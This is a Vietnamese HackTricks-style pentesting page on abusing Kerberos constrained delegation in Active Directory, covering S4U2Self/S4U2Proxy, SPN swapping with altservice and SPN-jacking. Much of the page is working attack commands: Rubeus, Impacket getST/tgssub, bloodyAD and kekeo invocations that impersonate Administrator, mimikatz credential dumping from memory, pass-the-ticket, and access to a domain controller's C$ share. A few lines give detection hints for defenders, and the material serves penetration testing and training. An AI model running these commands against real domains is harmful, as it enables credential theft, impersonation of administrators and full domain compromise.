# <span class="translation-source-anchor" id="constrained-delegation"></span>Ủy quyền bị giới hạn

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="constrained-delegation-1"></span>Ủy quyền bị giới hạn

Dùng cách này, quản trị viên miền có thể **cho phép** một máy tính **mạo danh người dùng hoặc máy tính** đối với bất kỳ **dịch vụ** nào trên một máy.

- **Dịch vụ cho người dùng đến chính nó (_S4U2self_):** Thông thường, bất kỳ **tài khoản dịch vụ nào sở hữu SPN** đều có thể nhận TGS cho chính nó thay mặt cho một người dùng bất kỳ. Nếu tài khoản cũng có [TrustedToAuthForDelegation](<https://msdn.microsoft.com/en-us/library/aa772300(v=vs.85).aspx>) (T2A4D) trong _userAccountControl_, TGS đó sẽ có thể **chuyển tiếp**, nhờ vậy chuyển đổi giao thức trở nên hữu ích trực tiếp cho **ủy quyền bị giới hạn kiểu cổ điển**.
- **Dịch vụ cho người dùng thông qua proxy (_S4U2proxy_):** Một **tài khoản dịch vụ** có thể nhận TGS thay mặt cho một người dùng tới các SPN được liệt kê trong **msDS-AllowedToDelegateTo**. Vé bằng chứng dùng trong S4U2Proxy phải là vé **có thể chuyển tiếp** tới dịch vụ được ủy quyền: hoặc là vé thật từ máy khách tới dịch vụ được lấy từ máy nạn nhân, hoặc là vé được tạo bằng **S4U2Self + T2A4D**.

**Lưu ý**: Nếu một người dùng được đánh dấu là ‘_Tài khoản nhạy cảm và không thể ủy quyền_’ trong AD, hoặc là thành viên của **Protected Users**, thông thường bạn sẽ **không thể mạo danh** họ thông qua ủy quyền bị giới hạn. Trong các miền hiện đại, hãy ưu tiên vật liệu **AES** thay vì chỉ dựa vào RC4 khi nhắm tới các tài khoản được bật ủy quyền.

Điều này có nghĩa là nếu bạn **chiếm được hàm băm của dịch vụ** , bạn có thể **mạo danh người dùng** và lấy **quyền truy cập** thay mặt họ vào bất kỳ **dịch vụ** nào trên các máy được chỉ định (có thể **leo thang đặc quyền**).

Hơn nữa, bạn **không chỉ có quyền truy cập vào dịch vụ mà người dùng có thể mạo danh, mà còn vào bất kỳ dịch vụ nào** vì SPN (tên dịch vụ được yêu cầu) không được kiểm tra (phần này trong vé không được mã hóa/ký). Do đó, nếu bạn có quyền truy cập vào **dịch vụ CIFS** , bạn cũng có thể truy cập **dịch vụ HOST** bằng cờ `/altservice` trong Rubeus, chẳng hạn. Điểm yếu tráo đổi SPN tương tự cũng bị khai thác bởi **Impacket getST -altservice** và các công cụ khác.

Ngoài ra, cần có **quyền truy cập dịch vụ LDAP trên DC** để khai thác **DCSync**.

```bash:Enumerate
# Powerview
Get-DomainUser -TrustedToAuth | select userprincipalname, name, msds-allowedtodelegateto
Get-DomainComputer -TrustedToAuth | select userprincipalname, name, msds-allowedtodelegateto

#ADSearch
ADSearch.exe --search "(&(objectCategory=computer)(msds-allowedtodelegateto=*))" --attributes cn,dnshostname,samaccountname,msds-allowedtodelegateto --json
```

```bash:Linux / LDAP enumeration
# NetExec: enumerate constrained / unconstrained / RBCD in one shot
nxc ldap dc.corp.local -u user -p 'Password123!' --find-delegation

# bloodyAD / msldap: LDAP-first enumeration from Linux
bloodyAD -H dc.corp.local -d corp.local -u user -p 'Password123!' msldap constrained
bloodyAD -H dc.corp.local -d corp.local -u user -p 'Password123!' msldap s4u2proxy
```

**Lưu ý cho người vận hành:** đừng chỉ dựa vào ảnh chụp màn hình **ADUC** hoặc BloodHound để rà soát **gMSA/sMSA** . Các tài khoản đó thường không hiển thị thẻ Delegation quen thuộc, vì vậy hãy liệt kê trực tiếp các thuộc tính thô **`userAccountControl`** và **`msDS-AllowedToDelegateTo`** .

```bash:Quick Way
# Generate TGT + TGS impersonating a user knowing the hash
Rubeus.exe s4u /user:sqlservice /domain:testlab.local /rc4:2b576acbe6bcfda7294d6bd18041b8fe /impersonateuser:administrator /msdsspn:"CIFS/dcorp-mssql.dollarcorp.moneycorp.local" /altservice:ldap /ptt
```

### <span class="translation-source-anchor" id="protocol-transition-vs-kerberos-only-constrained-delegation"></span>Ủy quyền bị giới hạn có chuyển đổi giao thức và chỉ dùng Kerberos

Nếu tài khoản bị xâm phạm có **T2A4D**, bạn thường có thể hoàn tất chuỗi **`S4U2Self -> S4U2Proxy`** đầy đủ chỉ với khóa dịch vụ/TGT.<sup>[[2]](#references)</sup>

Nếu tài khoản chỉ có **`msDS-AllowedToDelegateTo`** (chế độ cổ điển **"Chỉ dùng Kerberos"** ), việc ủy quyền vẫn có thể bị lạm dụng, nhưng vé bằng chứng cho S4U2Proxy phải là **vé người dùng tới dịch vụ có thể chuyển tiếp** dành cho dịch vụ được ủy quyền. Một cách là lấy vé TGS của nạn nhân từ **LSASS/ccache** rồi đưa vào giai đoạn thứ hai (`/tgs:` trong Rubeus). Vé S4U2Self **không thể chuyển tiếp** thì **không** đủ cho ủy quyền bị giới hạn kiểu cổ điển; nếu đó là vé bằng chứng duy nhất bạn có, hãy xem xét [Ủy quyền bị giới hạn dựa trên tài nguyên](resource-based-constrained-delegation.md).<sup>[[2]](#references)</sup>

Một hướng thay thế có điều kiện là thực hiện bước [RBCD](resource-based-constrained-delegation.md) đầu tiên tới dịch vụ ủy quyền: nếu bước này tạo ra vé **có thể chuyển tiếp** cho người dùng và dịch vụ dự kiến, thì có thể thử dùng vé đó làm bằng chứng cho bước S4U2Proxy chỉ dùng Kerberos tiếp theo. Hãy xác nhận các cờ của vé đầu tiên, SPN của dịch vụ được ủy quyền, danh sách cho phép đích của dịch vụ đó và mọi hạn chế ủy quyền của người dùng; chỉ kiểm soát một thuộc tính RBCD không chứng minh được rằng có thể thực hiện bước thứ hai.

### <span class="translation-source-anchor" id="cross-domain-constrained-delegation-notes-2025"></span>Lưu ý về ủy quyền bị giới hạn xuyên miền (từ năm 2025 trở đi)

Kể từ **Windows Server 2012/2012 R2** , KDC hỗ trợ **ủy quyền bị giới hạn xuyên miền/rừng** thông qua các phần mở rộng S4U2Proxy. Các bản dựng hiện đại (Windows Server 2016–2025) vẫn giữ hành vi này và bổ sung hai SID PAC để báo hiệu chuyển đổi giao thức:<sup>[[1]](#references)</sup>

- `S-1-18-1` (**AUTHENTICATION_AUTHORITY_ASSERTED_IDENTITY**) khi người dùng xác thực theo cách thông thường.
- `S-1-18-2` (**SERVICE_ASSERTED_IDENTITY**) khi dịch vụ xác nhận danh tính thông qua chuyển đổi giao thức.

Khi chuyển đổi giao thức được sử dụng xuyên miền, hãy tìm `SERVICE_ASSERTED_IDENTITY` trong PAC; điều này xác nhận bước S4U2Proxy đã thành công.<sup>[[1]](#references)</sup>

### <span class="translation-source-anchor" id="impacket--linux-tooling-altservice--full-s4u"></span>Công cụ Impacket / Linux (altservice và S4U đầy đủ)

Các phiên bản Impacket gần đây (0.11.x+) cung cấp cùng chuỗi S4U và khả năng hoán đổi SPN như Rubeus:<sup>[[2]](#references)</sup>

```bash
# Get TGT for delegating service (hash/aes)
getTGT.py contoso.local/websvc$ -hashes :8c6264140d5ae7d03f7f2a53088a291d

# S4U2self + S4U2proxy in one go, impersonating Administrator to CIFS then swapping to HOST
getST.py -spn CIFS/dc.contoso.local -altservice HOST/dc.contoso.local \
         -impersonate Administrator contoso.local/websvc$ \
         -hashes :8c6264140d5ae7d03f7f2a53088a291d -k -dc-ip 10.10.10.5

# Inject resulting ccache
export KRB5CCNAME=Administrator.ccache
smbclient -k //dc.contoso.local/C$ -c 'dir'

# If you already have a ticket/ccache for the right host, rewrite only the service class offline
# (same SPN-swapping idea as Rubeus /altservice)
tgssub.py -in Administrator.ccache -out Administrator_HOST.ccache -altservice host/dc.contoso.local
export KRB5CCNAME=Administrator_HOST.ccache
```

Nếu muốn tạo vé ST của người dùng trước (ví dụ: chỉ có hàm băm ngoại tuyến), hãy kết hợp **ticketer.py** với **getST.py** cho S4U2Proxy. `tgssub.py` cũng hữu ích khi bạn đã có ccache hoạt động và chỉ cần đổi lớp dịch vụ cho cùng một máy chủ. Xem vấn đề Impacket đang mở #1713 để biết các trục trặc hiện tại (KRB_AP_ERR_MODIFIED khi ST giả mạo không khớp với khóa SPN).<sup>[[2]](#references)</sup>

### <span class="translation-source-anchor" id="spn-jacking-redirecting-a-constrained-delegation-target"></span>Chiếm quyền SPN: chuyển hướng mục tiêu ủy quyền bị giới hạn

Ủy quyền bị giới hạn kiểu cổ điển cho phép một **chuỗi SPN** trong `msDS-AllowedToDelegateTo`, chứ không phải SID mục tiêu bất biến. Trong quá trình S4U2Proxy, KDC phân giải tài khoản hiện sở hữu SPN đó và mã hóa vé dịch vụ bằng khóa dài hạn của tài khoản ấy. Do đó, quyền kiểm soát tài khoản ủy quyền cùng với quyền `WriteSPN` trên một tài khoản dịch vụ/máy tính khác có thể chuyển hướng ràng buộc ủy quyền không đổi mà không cần `SeEnableDelegationPrivilege`.<sup>[[5]](#references)[[6]](#references)</sup>

Có hai biến thể:<sup>[[5]](#references)</sup>

- **Chiếm quyền SPN kiểu Ghost:** SPN được cho phép bị bỏ lại vì chủ sở hữu trước đó đã bị xóa, đổi tên hoặc SPN đã bị gỡ. Thêm SPN đó trực tiếp vào tài khoản mục tiêu mong muốn.
- **Chiếm quyền SPN đang hoạt động:** SPN vẫn thuộc về một tài khoản nguồn. Cơ chế xác thực SPN trùng lặp thường chặn thao tác ghi vào đích, vì vậy cần có `WriteSPN` trên cả hai đối tượng: gỡ SPN khỏi nguồn, thêm vào mục tiêu, lấy vé rồi khôi phục đăng ký ban đầu.

Luồng Linux trừu tượng sau đây di chuyển một SPN được cho phép, chạy S4U dưới danh nghĩa principal ủy quyền bị xâm phạm và ghi lại tên dịch vụ của vé thành một dịch vụ hữu ích trên mục tiêu mới.<sup>[[5]](#references)[[6]](#references)</sup>

```bash
# Omit this deletion for a ghost SPN
bloodyAD --host "$DC" -d "$DOMAIN" -u "$WRITER" -p "$PASSWORD" \
  msldap delspn "$SOURCE_DN" "$DELEGATED_SPN"

bloodyAD --host "$DC" -d "$DOMAIN" -u "$WRITER" -p "$PASSWORD" \
  msldap addspn "$TARGET_DN" "$DELEGATED_SPN"

getST.py -dc-ip "$DC_IP" -spn "$DELEGATED_SPN" \
  -impersonate Administrator -altservice "cifs/$TARGET_FQDN" \
  "$DOMAIN/$DELEGATING_ACCOUNT:$DELEGATING_PASSWORD"
```

`-altservice` là nguyên thủy thứ hai, tách biệt. Vé S4U2Proxy được mã hóa cho tài khoản hiện sở hữu `$DELEGATED_SPN`; vì tên dịch vụ của vé (`sname`) nằm ngoài phần thân vé đã mã hóa, công cụ có thể thay thế bằng một lớp dịch vụ/tên máy chủ khác có dịch vụ sử dụng cùng khóa tài khoản đó. Chiếm quyền SPN trước tiên thay đổi **khóa tài khoản nào** bảo vệ vé, còn việc thay thế lớp dịch vụ thay đổi **nơi vé đó được trình ra**.<sup>[[5]](#references)[[6]](#references)</sup>

Khi chiếm quyền SPN đang hoạt động, hãy đảo ngược hai thao tác ghi LDAP ngay sau khi lấy vé để tránh làm gián đoạn dịch vụ hợp pháp. Trên các DC đã bật kiểm tra nhật ký tài khoản máy tính, hãy tìm sự kiện Security **4742** trong đó `servicePrincipalName` bị gỡ khỏi một máy tính rồi được thêm vào máy tính khác ngay sau đó, đặc biệt khi tên máy chủ của SPN khác với `dNSHostName` của đích. Đối chiếu với sự kiện **4769**: S4U2Self trình cùng một tài khoản làm máy khách/dịch vụ, còn S4U2Proxy điền **Transited Services**.<sup>[[5]](#references)</sup>

### <span class="translation-source-anchor" id="configuring-delegation-on-a-controlled-account"></span>Cấu hình ủy quyền trên tài khoản được kiểm soát

Quy trình này yêu cầu **quyền ghi hiệu lực** đối với các thuộc tính ủy quyền của tài khoản máy tính hoặc dịch vụ (ví dụ: `GenericAll`, hoặc `WriteDACL` rồi thay đổi ACL) **và** quyền người dùng `SeEnableDelegationPrivilege` dành cho tài khoản thực hiện thay đổi LDAP. Microsoft yêu cầu quyền đó khi sửa đổi `msDS-AllowedToDelegateTo`; chỉ có quyền kiểm soát đối tượng thì không thể vượt qua yêu cầu này. Kiểm tra cả hai điều kiện tiên quyết trước khi dùng ứng dụng LDAP như **bloodyAD** để thiết lập ủy quyền chuyển tiếp giao thức ủy quyền.<sup>[[Microsoft ADTS modify-operation security checks](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-adts/c714e48c-ea21-48b0-913d-fc065ab3dda3)]</sup>

```bash
# Set TRUSTED_TO_AUTH_FOR_DELEGATION and point delegation to CIFS/DC
KRB5CCNAME=owned.ccache bloodyAD -d corp.local -k --host dc.corp.local add uac WEBSRV$ -f TRUSTED_TO_AUTH_FOR_DELEGATION
KRB5CCNAME=owned.ccache bloodyAD -d corp.local -k --host dc.corp.local set object WEBSRV$ msDS-AllowedToDelegateTo -v 'cifs/dc.corp.local'
```

Một tài khoản máy tính hiện có vẫn có thể là đối tượng tiềm năng ngay cả khi `ms-DS-MachineAccountQuota` bằng 0; hạn mức đó giới hạn cách tạo máy tính mới mặc định, chứ không giới hạn quyền trên một đối tượng hiện có. Để sử dụng cấu hình ủy quyền này, bạn cũng cần quyền kiểm soát khóa hoặc mật khẩu của tài khoản ủy quyền, một tên dịch vụ chính hợp lệ và một người dùng mục tiêu có thể ủy quyền thông tin xác thực. Cần kiểm tra riêng các điều kiện này và quyền truy cập thư mục thực tế.

- Bước 1: **Lấy TGT của dịch vụ được cho phép**

```bash:Get TGT
# The first step is to get a TGT of the service that can impersonate others
## If you are SYSTEM in the server, you might take it from memory
.\Rubeus.exe triage
.\Rubeus.exe dump /luid:0x3e4 /service:krbtgt /nowrap

# If you are SYSTEM, you might get the AES key or the RC4 hash from memory and request one
## Get AES/RC4 with mimikatz
mimikatz sekurlsa::ekeys

## Request with aes
tgt::ask /user:dcorp-adminsrv$ /domain:sub.domain.local /aes256:babf31e0d787aac5c9cc0ef38c51bab5a2d2ece608181fb5f1d492ea55f61f05
.\Rubeus.exe asktgt /user:dcorp-adminsrv$ /aes256:babf31e0d787aac5c9cc0ef38c51bab5a2d2ece608181fb5f1d492ea55f61f05 /opsec /nowrap

# Request with RC4
tgt::ask /user:dcorp-adminsrv$ /domain:sub.domain.local /rc4:8c6264140d5ae7d03f7f2a53088a291d
.\Rubeus.exe asktgt /user:dcorp-adminsrv$ /rc4:cc098f204c5887eaa8253e7c2749156f /outfile:TGT_websvc.kirbi
```

> [!WARNING]
> Có **những cách khác để lấy vé TGT** hoặc **RC4** hay **AES256** mà không cần là SYSTEM trên máy tính, chẳng hạn như Printer Bug và ủy quyền không giới hạn, chuyển tiếp NTLM và lạm dụng Active Directory Certificate Service
>
> **Chỉ cần có vé TGT đó (hoặc giá trị băm), bạn có thể thực hiện cuộc tấn công này mà không cần xâm nhập toàn bộ máy tính.**

- Bước 2: **Lấy TGS cho dịch vụ bằng cách mạo danh người dùng**

```bash:Using Rubeus
# Obtain a TGS of the Administrator user to self
.\Rubeus.exe s4u /ticket:TGT_websvc.kirbi /impersonateuser:Administrator /outfile:TGS_administrator

# Obtain service TGS impersonating Administrator (CIFS)
.\Rubeus.exe s4u /ticket:TGT_websvc.kirbi /tgs:TGS_administrator_Administrator@DOLLARCORP.MONEYCORP.LOCAL_to_websvc@DOLLARCORP.MONEYCORP.LOCAL /msdsspn:"CIFS/dcorp-mssql.dollarcorp.moneycorp.local" /outfile:TGS_administrator_CIFS

#Impersonate Administrator on different service (HOST)
.\Rubeus.exe s4u /ticket:TGT_websvc.kirbi /tgs:TGS_administrator_Administrator@DOLLARCORP.MONEYCORP.LOCAL_to_websvc@DOLLARCORP.MONEYCORP.LOCAL /msdsspn:"CIFS/dcorp-mssql.dollarcorp.moneycorp.local" /altservice:HOST /outfile:TGS_administrator_HOST

# Get S4U TGS + Service impersonated ticket in 1 cmd (instead of 2)
.\Rubeus.exe s4u /impersonateuser:Administrator /msdsspn:"CIFS/dcorp-mssql.dollarcorp.moneycorp.local" /user:dcorp-adminsrv$ /ticket:TGT_websvc.kirbi /nowrap

#Load ticket in memory
.\Rubeus.exe ptt /ticket:TGS_administrator_CIFS_HOST-dcorp-mssql.dollarcorp.moneycorp.local
```

```bash:kekeo + Mimikatz
#Obtain a TGT for the constrained-delegation user
tgt::ask /user:dcorp-adminsrv$ /domain:dollarcorp.moneycorp.local /rc4:8c6264140d5ae7d03f7f2a53088a291d

#Get a TGS for the service you are allowed (in this case time) and for other one (in this case LDAP)
tgs::s4u /tgt:TGT_dcorpadminsrv$@DOLLARCORP.MONEYCORP.LOCAL_krbtgt~dollarcorp.moneycorp.local@DOLLAR CORP.MONEYCORP.LOCAL.kirbi /user:Administrator@dollarcorp.moneycorp.local /service:time/dcorp-dc.dollarcorp.moneycorp.LOCAL|ldap/dcorpdc.dollarcorp.moneycorp.LOCAL

#Load the TGS in memory
Invoke-Mimikatz -Command '"kerberos::ptt TGS_Administrator@dollarcorp.moneycorp.local@DOLLARCORP.MONEYCORP.LOCAL_ldap~ dcorp-dc.dollarcorp.moneycorp.LOCAL@DOLLARCORP.MONEYCORP.LOCAL_ALT.kirbi"'
```

[**Tìm hiểu thêm tại ired.team.**](https://www.ired.team/offensive-security-experiments/active-directory-kerberos-abuse/abusing-kerberos-constrained-delegation) và [**https://posts.specterops.io/kerberosity-killed-the-domain-an-offensive-kerberos-overview-eb04b1402c61**](https://posts.specterops.io/kerberosity-killed-the-domain-an-offensive-kerberos-overview-eb04b1402c61)<sup>[[3]](#references)[[4]](#references)</sup>

## <span class="translation-source-anchor" id="references"></span>Tài liệu tham khảo

- [1] [Tổng quan về ủy quyền Kerberos bị giới hạn (Microsoft Learn, 2025)](https://learn.microsoft.com/en-us/windows-server/security/kerberos/kerberos-constrained-delegation-overview)
- [2] [Lạm dụng ủy quyền với Impacket (Phần 2): Ủy quyền bị giới hạn (Black Hills, 2025)](https://www.blackhillsinfosec.com/abusing-delegation-with-impacket-part-2/)
- [3] [Ủy quyền Kerberos bị giới hạn (ired.team)](https://www.ired.team/offensive-security-experiments/active-directory-kerberos-abuse/abusing-kerberos-constrained-delegation)
- [4] [Kerberosity đã hạ gục miền: Tổng quan về Kerberos theo hướng tấn công (SpecterOps)](https://posts.specterops.io/kerberosity-killed-the-domain-an-offensive-kerberos-overview-eb04b1402c61)
- [5] [Elad Shamir - SPN-jacking: Trường hợp đặc biệt trong lạm dụng WriteSPN](https://www.semperis.com/blog/spn-jacking-an-edge-case-in-writespn-abuse/)
- [6] [0xdf - HTB Cướp biển](https://0xdf.gitlab.io/2026/09/05/htb-pirate.html)

{{#include ../../banners/hacktricks-training.md}}
